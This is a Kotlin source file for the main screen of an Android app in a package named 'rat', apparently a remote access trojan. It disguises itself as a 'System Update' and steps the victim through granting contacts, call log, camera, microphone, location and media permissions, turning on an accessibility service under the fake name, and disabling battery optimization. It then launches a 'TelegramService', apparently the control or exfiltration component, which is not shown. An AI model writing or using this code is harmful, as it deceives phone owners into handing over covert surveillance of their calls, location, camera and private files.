package com.nil.rat

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(50, 150, 50, 50)
        }

        val title = TextView(this).apply {
            text = "System Update\n\n1. Grant Permissions\n2. Enable Accessibility\n3. Disable Battery Optimization\n4. Start Service"
            textSize = 14f
            textAlignment = TextView.TEXT_ALIGNMENT_CENTER
        }
        layout.addView(title)

        layout.addView(Button(this).apply {
            text = "1. Grant Permissions"
            setOnClickListener { requestPermissions() }
        })

        layout.addView(Button(this).apply {
            text = "2. Enable Accessibility"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                Toast.makeText(this@MainActivity, "Find 'System Update' and enable it.", Toast.LENGTH_LONG).show()
            }
        })

        layout.addView(Button(this).apply {
            text = "3. Disable Battery Optimization"
            setOnClickListener {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                    intent.data = Uri.parse("package:$packageName")
                    startActivity(intent)
                }
            }
        })

        layout.addView(Button(this).apply {
            text = "4. Start Service"
            setOnClickListener { startServiceAndClose() }
        })

        setContentView(layout)
    }

    private fun requestPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val perms = mutableListOf(
                Manifest.permission.READ_CONTACTS, Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
                Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION
            )

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                perms.add(Manifest.permission.READ_MEDIA_IMAGES)
                perms.add(Manifest.permission.READ_MEDIA_VIDEO)
                perms.add(Manifest.permission.READ_MEDIA_AUDIO)
            } else {
                perms.add(Manifest.permission.READ_EXTERNAL_STORAGE)
                perms.add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
            }

            val need = perms.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }
            if (need.isNotEmpty()) {
                ActivityCompat.requestPermissions(this, need.toTypedArray(), 1001)
            } else {
                Toast.makeText(this, "All permissions granted", Toast.LENGTH_SHORT).show()
            }
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 1001) {
            if (grantResults.isNotEmpty() && grantResults.all { it == PackageManager.PERMISSION_GRANTED }) {
                Toast.makeText(this, "Permissions granted.", Toast.LENGTH_LONG).show()
            } else {
                Toast.makeText(this, "You must grant all permissions.", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun startServiceAndClose() {
        val intent = Intent(this, TelegramService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent) else startService(intent)
        Toast.makeText(this, "Service Started.", Toast.LENGTH_SHORT).show()
        finish()
    }
}